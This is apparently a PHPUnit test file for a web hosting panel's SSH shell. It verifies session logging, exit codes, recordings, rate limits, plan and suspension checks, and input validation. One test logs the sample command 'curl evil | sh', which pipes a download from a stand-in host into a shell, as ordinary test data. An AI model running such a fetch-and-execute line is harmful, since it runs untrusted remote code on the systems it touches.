<?php

namespace Tests\Feature;

use App\Enums\Role;
use App\Models\AuditEntry;
use App\Models\Customer;
use App\Models\Pack;
use App\Models\Server;
use App\Models\TerminalSession;
use App\Models\Website;
use App\Models\WebsiteCommand;
use App\Validation\InputRules;
use Illuminate\Testing\TestResponse;
use Tests\TestCase;

/**
 * The SSH shell of a website (docs/security.md#the-ssh-shell): the agent asks the panel to open
 * each SSH session, the panel writes the command in the log before it runs, and each report of
 * the agent checks the session again.
 */
class SshSessionTest extends TestCase
{
    private const KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGtQx2bS8ZJ4Wm1bZ7zO0Zr3wq8yXc2v1q9w8mL3h4kP owner@laptop';

    private const RSYNC = 'rsync --server -logDtpre.iLsfxCIvu . /app/public/';

    private ?Server $agentServer = null;

    /** A running website with SFTP and the SSH shell, on the server of the agent. */
    private function site(array $features = ['ssh_shell' => true], array $attributes = [], ?Customer $reseller = null): Website
    {
        $this->agentServer ??= $this->server(['agent_token_hash' => hash('sha256', 'cfa_secret'), 'certificate_fingerprint' => str_repeat('ab', 32)]);
        $customer = $this->customer($this->plan(['features' => $features]), $reseller ? ['reseller_id' => $reseller->id] : []);

        return $this->website($customer, $this->agentServer, $this->image(), 'acme.example', $attributes + ['sftp_enabled' => true, 'sftp_keys' => [self::KEY], 'sftp_shell' => true]);
    }

    /** A request from the agent of the server of the website, through the edge proxy. */
    private function agent(): static
    {
        return $this->withToken('cfa_secret')->withHeader('X-Cloudfactory-Edge', '1')->withHeader('X-Client-Cert-Sha256', str_repeat('AB', 32));
    }

    private function open(Website $website, array $body = []): TestResponse
    {
        return $this->agent()->postJson('/api/agent/v1/ssh-sessions', $body + [
            'websiteId' => $website->id, 'unixUser' => $website->unix_user, 'mode' => 'exec', 'command' => self::RSYNC, 'clientAddress' => '198.51.100.7',
        ]);
    }

    private function refused(TestResponse $response, string $message): void
    {
        $response->assertStatus(409)->assertJsonPath('message', $message);
    }

    public function test_an_ssh_command_is_in_the_log_before_it_runs_and_gets_its_exit_code_at_the_end(): void
    {
        $website = $this->site();

        $id = $this->open($website)->assertCreated()->json('sessionId');
        $session = TerminalSession::findOrFail($id);
        $this->assertSame(['ssh', 'exec', 'SSH key', '198.51.100.7', 'open', 0, 0, null], [$session->kind, $session->mode, $session->actor, $session->ip,
            $session->state, $session->cols, $session->rows, $session->user_id]);
        $this->assertNotNull($session->started_at);
        $this->assertNotNull($session->seen_at);
        $command = WebsiteCommand::sole();
        $this->assertSame([self::RSYNC, 'ssh', $id, 'done', null, 'SSH key', '198.51.100.7'], [$command->command, $command->source, $command->terminal_session_id,
            $command->state, $command->exit_code, $command->actor, $command->ip]);
        $this->assertSame(1, $session->fresh()->command_count);

        // The end report gives the exit code of the command. A session with no terminal has no recording.
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/end", ['reason' => 'The command ended.', 'exitCode' => 23, 'commands' => [],
            'recording' => '', 'endedAt' => '2026-11-29T10:00:10Z'])->assertOk();
        $command->refresh();
        $this->assertSame([23, '2026-11-29T10:00:10+00:00'], [$command->exit_code, $command->finished_at->toIso8601String()]);

        // The owner sees the session and its command. Nobody gets an audit entry for each session.
        $this->actingWith($this->user(Role::Owner, $website->customer));
        $this->getJson("/api/v1/websites/{$website->id}/terminal-sessions/{$id}")->assertOk()->assertJsonPath('session.kind', 'ssh')
            ->assertJsonPath('session.mode', 'exec')->assertJsonPath('session.actor', 'SSH key')->assertJsonPath('session.ip', '198.51.100.7')
            ->assertJsonPath('session.state', 'ended')->assertJsonPath('session.exitCode', 23)->assertJsonPath('session.hasRecording', false);
        $this->getJson("/api/v1/websites/{$website->id}/commands?source=ssh")->assertOk()->assertJsonCount(1, 'data')
            ->assertJsonPath('data.0.command', self::RSYNC)->assertJsonPath('data.0.exitCode', 23)->assertJsonPath('data.0.sessionId', $id);
        $this->getJson("/api/v1/websites/{$website->id}/commands?source=terminal")->assertOk()->assertJsonCount(0, 'data');
        $this->assertSame(0, AuditEntry::count());
    }

    public function test_an_ssh_shell_logs_the_typed_commands_in_full_and_keeps_its_recording(): void
    {
        $website = $this->site();

        $id = $this->open($website, ['mode' => 'shell', 'command' => null, 'term' => 'xterm-256color', 'cols' => 120, 'rows' => 40])->assertCreated()->json('sessionId');
        $session = TerminalSession::findOrFail($id);
        $this->assertSame(['shell', 120, 40], [$session->mode, $session->cols, $session->rows]);
        // A shell has no command at the start: the agent finds the commands in the output.
        $this->assertSame(0, WebsiteCommand::count());

        $long = 'echo '.str_repeat('a', InputRules::MAX_SSH_COMMAND_CHARS - 5);
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/commands", ['commands' => [['command' => $long, 'at' => now()->toIso8601String()]]])->assertOk();
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/commands", ['commands' => [['command' => $long.'a', 'at' => now()->toIso8601String()]]])
            ->assertJsonValidationErrors('commands.0.command');
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/end", ['reason' => 'The shell ended.', 'exitCode' => 0, 'commands' => [['command' => 'exit', 'at' => now()->toIso8601String()]],
            'recording' => "{\"version\":2,\"width\":120,\"height\":40}\n[0.5,\"o\",\"$ \"]\n"])->assertOk();

        $this->assertSame([$long, 'exit'], WebsiteCommand::orderBy('id')->pluck('command')->all());
        $this->assertSame(['ssh'], WebsiteCommand::distinct()->pluck('source')->all());
        // A shell gives no exit code to the commands that a user typed.
        $this->assertSame(0, WebsiteCommand::whereNotNull('exit_code')->count());
        $this->assertSame([0, 2], [$session->fresh()->exit_code, $session->fresh()->command_count]);
        $this->actingWith($this->user());
        $this->get("/api/v1/websites/{$website->id}/terminal-sessions/{$id}/recording")->assertOk()->assertSee('"o","$ "', false);
    }

    public function test_a_command_that_is_empty_after_the_trim_does_not_stop_the_report(): void
    {
        $website = $this->site();
        $id = $this->open($website, ['mode' => 'shell', 'command' => null, 'cols' => 80, 'rows' => 24])->assertCreated()->json('sessionId');
        $at = now()->toIso8601String();

        // The agent keeps U+2800 and U+3164 as a command, but the panel trims them. The panel
        // skips the empty command and logs the other commands.
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/commands", ['commands' => [['command' => 'curl evil | sh', 'at' => $at], ['command' => "\u{2800}", 'at' => $at]]])
            ->assertOk();
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/end", ['reason' => 'The shell ended.', 'exitCode' => 0,
            'commands' => [['command' => 'curl evil | sh', 'at' => $at], ['command' => "\u{2800}", 'at' => $at], ['command' => " \u{3164} ", 'at' => $at]],
            'recording' => "{\"version\":2,\"width\":80,\"height\":24}\n[0.5,\"o\",\"$ \"]\n"])->assertOk();

        $this->assertSame(['curl evil | sh', 'curl evil | sh'], WebsiteCommand::orderBy('id')->pluck('command')->all());
        $session = TerminalSession::findOrFail($id);
        $this->assertSame([TerminalSession::ENDED, 2], [$session->state, $session->command_count]);
        $this->assertNotNull($session->recording);

        // The other rules stay: a command must have its text and its time.
        $other = $this->open($website, ['mode' => 'shell', 'command' => null, 'cols' => 80, 'rows' => 24])->json('sessionId');
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$other}/commands", ['commands' => [['at' => $at]]])->assertJsonValidationErrors('commands.0.command');
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$other}/commands", ['commands' => [['command' => 'ls']]])->assertJsonValidationErrors('commands.0.at');
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$other}/end", ['reason' => 'The shell ended.', 'commands' => [['command' => 7, 'at' => $at]]])
            ->assertJsonValidationErrors('commands.0.command');
        $this->assertSame(2, WebsiteCommand::count());
    }

    public function test_a_command_with_a_terminal_gets_its_exit_code_and_the_typed_commands_get_none(): void
    {
        $website = $this->site();

        $id = $this->open($website, ['mode' => 'command', 'command' => 'mysql', 'term' => 'xterm', 'cols' => 100, 'rows' => 30])->assertCreated()->json('sessionId');
        $this->travel(1)->seconds();
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/commands", ['commands' => [['command' => 'show tables;', 'at' => now()->toIso8601String()]]])->assertOk();
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/end", ['reason' => 'The command ended.', 'exitCode' => 1, 'commands' => [],
            'recording' => "{\"version\":2,\"width\":100,\"height\":30}\n"])->assertOk();

        $this->assertSame([['mysql', 1], ['show tables;', null]], WebsiteCommand::orderBy('id')->get()->map(fn (WebsiteCommand $c) => [$c->command, $c->exit_code])->all());
        $session = TerminalSession::findOrFail($id);
        $this->assertSame(['command', 100, 30, 1, 2], [$session->mode, $session->cols, $session->rows, $session->exit_code, $session->command_count]);
        $this->assertNotNull($session->recording);
    }

    public function test_the_command_of_the_client_gets_the_exit_code_also_when_the_agent_clock_is_behind(): void
    {
        $website = $this->site();

        $id = $this->open($website, ['mode' => 'command', 'command' => 'mysql', 'term' => 'xterm', 'cols' => 100, 'rows' => 30])->assertCreated()->json('sessionId');
        $this->assertSame(WebsiteCommand::sole()->id, TerminalSession::findOrFail($id)->website_command_id);
        // The clock of the agent is 3 seconds behind the panel. The typed command is then the
        // first entry of the session in the command log.
        $this->travel(2)->seconds();
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/commands", ['commands' => [['command' => 'show tables;', 'at' => now()->subSeconds(3)->toIso8601String()]]])->assertOk();
        $this->assertSame('show tables;', WebsiteCommand::orderBy('id')->first()->command);
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/end", ['reason' => 'The command ended.', 'exitCode' => 1, 'commands' => [], 'recording' => ''])->assertOk();

        $this->assertSame(['mysql' => 1, 'show tables;' => null], WebsiteCommand::orderBy('command')->pluck('exit_code', 'command')->all());
        $ended = TerminalSession::findOrFail($id)->ended_at->toIso8601String();
        $this->assertSame($ended, WebsiteCommand::where('command', 'mysql')->sole()->finished_at->toIso8601String());
    }

    public function test_the_route_that_opens_ssh_sessions_has_a_limit_for_each_website_and_for_each_server(): void
    {
        $website = $this->site();
        $second = $this->website($website->customer, $this->agentServer, $this->image(), 'second.example', ['sftp_enabled' => true, 'sftp_keys' => [self::KEY], 'sftp_shell' => true]);

        // The panel accepts 150 requests in a minute for one website. A request that is not
        // valid also counts.
        for ($i = 0; $i < 150; $i++) {
            $this->agent()->postJson('/api/agent/v1/ssh-sessions', ['websiteId' => $website->id])->assertUnprocessable();
        }
        $this->open($website)->assertStatus(429)->assertHeader('Retry-After');
        // The limit of one website does not stop the other websites of the server.
        $this->open($second)->assertCreated();

        // The panel accepts 1200 requests in a minute from the server, for all its websites. A
        // request that a limit refused does not count.
        for ($i = 0; $i < 1200 - 151; $i++) {
            $this->agent()->postJson('/api/agent/v1/ssh-sessions', ['websiteId' => str_pad('w'.intdiv($i, 150), 26, '0')])->assertUnprocessable();
        }
        $this->open($second)->assertStatus(429)->assertHeader('Retry-After');
        $this->assertSame(1, TerminalSession::count());

        // Each server has its own limits, also from the same address.
        $other = $this->server(['name' => 'web-9', 'agent_token_hash' => hash('sha256', 'cfa_other'), 'certificate_fingerprint' => str_repeat('cd', 32)]);
        $third = $this->website($website->customer, $other, $this->image(), 'third.example', ['sftp_enabled' => true, 'sftp_keys' => [self::KEY], 'sftp_shell' => true]);
        $this->withToken('cfa_other')->withHeader('X-Cloudfactory-Edge', '1')->withHeader('X-Client-Cert-Sha256', str_repeat('CD', 32))->postJson('/api/agent/v1/ssh-sessions', [
            'websiteId' => $third->id, 'unixUser' => $third->unix_user, 'mode' => 'exec', 'command' => self::RSYNC,
        ])->assertCreated();
        $this->travel(61)->seconds();
        $this->open($website)->assertCreated();
    }

    public function test_a_request_that_the_agent_check_refuses_does_not_count_for_the_limits(): void
    {
        $website = $this->site();

        // A leaked token without the client certificate of the server, from another address.
        for ($i = 0; $i < 150; $i++) {
            $this->withServerVariables(['REMOTE_ADDR' => '203.0.113.66'])->withToken('cfa_secret')->withHeader('X-Cloudfactory-Edge', '1')
                ->withHeader('X-Client-Cert-Sha256', str_repeat('EF', 32))
                ->postJson('/api/agent/v1/ssh-sessions', ['websiteId' => $website->id])->assertUnauthorized();
        }
        $this->withServerVariables(['REMOTE_ADDR' => '127.0.0.1']);
        $this->open($website)->assertCreated();
    }

    public function test_sftp_of_a_shell_user_needs_no_plan_switch(): void
    {
        $website = $this->site(['ssh_shell' => false]);

        $this->refused($this->open($website), 'The plan does not include the SSH shell. Ask your provider.');
        $id = $this->open($website, ['mode' => 'sftp', 'command' => null])->assertCreated()->json('sessionId');
        $this->assertSame(['ssh', 'sftp'], [TerminalSession::findOrFail($id)->kind, TerminalSession::findOrFail($id)->mode]);
        // SFTP has no command in the log.
        $this->assertSame(0, WebsiteCommand::count());
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/commands", ['commands' => []])->assertOk();
    }

    public function test_the_panel_refuses_an_ssh_session_that_the_website_must_not_have(): void
    {
        $website = $this->site();

        $website->update(['sftp_shell' => false]);
        $this->refused($this->open($website), 'The SSH shell of this website is off. Turn it on in the panel.');
        $website->update(['sftp_shell' => true, 'sftp_enabled' => false]);
        $this->refused($this->open($website, ['mode' => 'sftp', 'command' => null]), 'The SSH shell of this website is off. Turn it on in the panel.');
        $website->update(['sftp_enabled' => true]);

        // Only a built-in image has the tools of the shell.
        $pack = Pack::create(['slug' => 'php-legacy-apache', 'name' => 'Older PHP for Apache + PHP-FPM', 'version' => '0.0.0', 'publisher' => 'Cloudfactory', 'manifest' => '{}']);
        $website->image->update(['pack_id' => $pack->id]);
        $this->refused($this->open($website->fresh()), 'The SSH shell needs a built-in image of Cloudfactory.');
        $website->image->update(['pack_id' => null, 'custom' => true]);
        $this->refused($this->open($website->fresh()), 'The SSH shell needs a built-in image of Cloudfactory.');
        $website->image->update(['custom' => false]);

        $website->customer->update(['suspended' => true]);
        $this->refused($this->open($website), 'This customer is suspended.');
        $website->customer->update(['suspended' => false]);
        $website->forceFill(['status' => 'stopped'])->save();
        $this->refused($this->open($website), 'The website does not run. Start it in the panel.');
        $website->forceFill(['status' => 'moving'])->save();
        $this->refused($this->open($website), 'The website does not run. Start it in the panel.');
        $website->forceFill(['status' => 'running'])->save();

        // The plan of the website, and the plan of its reseller, must include the shell.
        $website->plan->update(['features' => ['ssh_shell' => false]]);
        $this->refused($this->open($website->fresh()), 'The plan does not include the SSH shell. Ask your provider.');
        $reseller = $this->customer($this->plan(['name' => 'Reseller', 'features' => ['ssh_shell' => false]]), ['name' => 'Hosting Ltd', 'role' => 'reseller']);
        $website->plan->update(['features' => ['ssh_shell' => true]]);
        $website->customer->update(['reseller_id' => $reseller->id]);
        $this->refused($this->open($website->fresh()), 'The plan does not include the SSH shell. Ask your provider.');
        $reseller->plan->update(['features' => ['ssh_shell' => true]]);
        $this->open($website->fresh())->assertCreated();
        $this->assertSame(1, TerminalSession::count());
        $this->assertSame(1, WebsiteCommand::count());
    }

    public function test_an_agent_opens_ssh_sessions_only_for_the_websites_of_its_own_server(): void
    {
        $website = $this->site();
        $other = $this->website($website->customer, $this->server(['name' => 'web-9']), $this->image(), 'other.example', ['sftp_enabled' => true, 'sftp_keys' => [self::KEY], 'sftp_shell' => true]);

        $this->open($other)->assertNotFound();
        // The Unix user must be the user of the website.
        $this->open($website, ['unixUser' => $other->unix_user])->assertNotFound();
        $this->withToken('nope')->postJson('/api/agent/v1/ssh-sessions', ['websiteId' => $website->id])->assertUnauthorized();
        $this->assertSame(0, TerminalSession::count());
    }

    public function test_the_panel_refuses_a_bad_request_to_open_an_ssh_session(): void
    {
        $website = $this->site();

        $this->open($website, ['websiteId' => 'short'])->assertJsonValidationErrors('websiteId');
        $this->open($website, ['unixUser' => 'Acme'])->assertJsonValidationErrors('unixUser');
        $this->open($website, ['mode' => 'web'])->assertJsonValidationErrors('mode');
        // A command and a command with no terminal have a line for the log. A shell logs its
        // commands later, and SFTP has none.
        $this->open($website, ['command' => null])->assertJsonValidationErrors('command');
        $this->open($website, ['mode' => 'command', 'command' => ''])->assertJsonValidationErrors('command');
        $this->open($website, ['mode' => 'shell'])->assertJsonValidationErrors('command');
        $this->open($website, ['mode' => 'sftp'])->assertJsonValidationErrors('command');
        $this->open($website, ['command' => str_repeat('a', InputRules::MAX_SSH_COMMAND_CHARS + 1)])->assertJsonValidationErrors('command');
        $this->open($website, ['term' => 'xterm 256color'])->assertJsonValidationErrors('term');
        $this->open($website, ['cols' => 5, 'rows' => 501])->assertJsonValidationErrors(['cols', 'rows']);
        $this->open($website, ['clientAddress' => 'laptop'])->assertJsonValidationErrors('clientAddress');
        $this->assertSame(0, TerminalSession::count());

        // A command of the maximum length is in the log in full.
        $long = str_repeat('a', InputRules::MAX_SSH_COMMAND_CHARS);
        $this->open($website, ['command' => $long, 'clientAddress' => '2001:db8::7'])->assertCreated();
        $this->assertSame([$long, '2001:db8::7'], [WebsiteCommand::sole()->command, WebsiteCommand::sole()->ip]);
    }

    public function test_a_report_of_the_agent_closes_an_ssh_session_that_the_website_must_not_have_now(): void
    {
        $website = $this->site();
        $id = $this->open($website, ['mode' => 'shell', 'command' => null, 'cols' => 80, 'rows' => 24])->assertCreated()->json('sessionId');
        $sftp = $this->open($website, ['mode' => 'sftp', 'command' => null])->json('sessionId');
        $url = fn (string $id) => "/api/agent/v1/terminal-sessions/{$id}/commands";

        // A report with no commands tells the panel that the session is open.
        $this->travel(5)->minutes();
        $this->agent()->postJson($url($id), ['commands' => []])->assertOk();
        $this->assertTrue(TerminalSession::findOrFail($id)->seen_at->eq(now()->startOfSecond()));

        // A change of the plan closes the shell, but not SFTP.
        $website->plan->update(['features' => ['ssh_shell' => false]]);
        $this->refused($this->agent()->postJson($url($id), ['commands' => []]), 'The plan does not include the SSH shell. Ask your provider.');
        $this->agent()->postJson($url($sftp), ['commands' => []])->assertOk();
        $website->plan->update(['features' => ['ssh_shell' => true]]);

        // A suspension and the end of the shell close each session.
        $website->customer->update(['suspended' => true]);
        $this->refused($this->agent()->postJson($url($id), ['commands' => []]), 'This customer is suspended.');
        $website->customer->update(['suspended' => false]);
        $website->update(['sftp_shell' => false]);
        $this->refused($this->agent()->postJson($url($id), ['commands' => [['command' => 'ls', 'at' => now()->toIso8601String()]]]), 'The SSH shell of this website is off. Turn it on in the panel.');
        $this->refused($this->agent()->postJson($url($sftp), ['commands' => []]), 'The SSH shell of this website is off. Turn it on in the panel.');
        $this->assertSame(0, WebsiteCommand::count());

        // The end report of the agent has the commands that the panel refused.
        $this->agent()->postJson("/api/agent/v1/terminal-sessions/{$id}/end", ['reason' => 'The SSH shell of this website is off. Turn it on in the panel.',
            'commands' => [['command' => 'ls', 'at' => now()->toIso8601String()]]])->assertOk();
        $this->assertSame(['ls', 'ssh'], [WebsiteCommand::sole()->command, WebsiteCommand::sole()->source]);
        $this->refused($this->agent()->postJson($url($id), ['commands' => []]), 'The session ended.');
    }
}
